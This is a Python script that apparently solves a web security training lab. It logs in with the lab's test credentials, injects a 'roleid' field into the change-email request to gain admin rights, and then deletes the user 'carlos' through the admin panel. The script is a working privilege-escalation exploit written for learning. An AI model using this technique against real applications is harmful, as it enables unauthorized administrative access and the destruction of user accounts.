import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

session = requests.Session()

base_url = input("Enter lab URL: ")
# base_url = "https://0af8002b039b14e6803dad4700fe0075.web-security-academy.net"

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

# response = session.get(login_url)

# soup = BeautifulSoup(response.text, "html.parser")

# csrf = soup.find("input", {"name": "csrf"})["value"]

login_data = {
    "username": "wiener",
    "password": "peter",
    # "csrf": csrf
}
print("=" * 60)
print("Logging in as wiener")
response = session.post(login_url, data=login_data)
print(f"Status Code: {response.status_code}")
print("=" * 60)
print("Checking update email functionality")
email_data = {
    "email": "test@gmail.com"
}
response = session.post(urljoin(base_url, "/my-account/change-email"), json=email_data, allow_redirects=False)
print(response.text)
print("=" * 60)
print("Changing roleid to 2 to become admin")
admin_post_data = {
    "email": "test@gmail.com",
    "roleid": 2
}
response = session.post(urljoin(base_url, "/my-account/change-email"), json=admin_post_data, allow_redirects=False)
print(response.text)
print("=" * 60)

print("Getting the /admin URL")
response = session.get(urljoin(base_url, "admin"))
print(f"Status Code: {response.status_code}")

print("=" * 60)
response = session.get(urljoin(base_url, "admin"))

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

print("Getting carlos delete link: ")

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("User deleted successfully")
else:
    print("User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)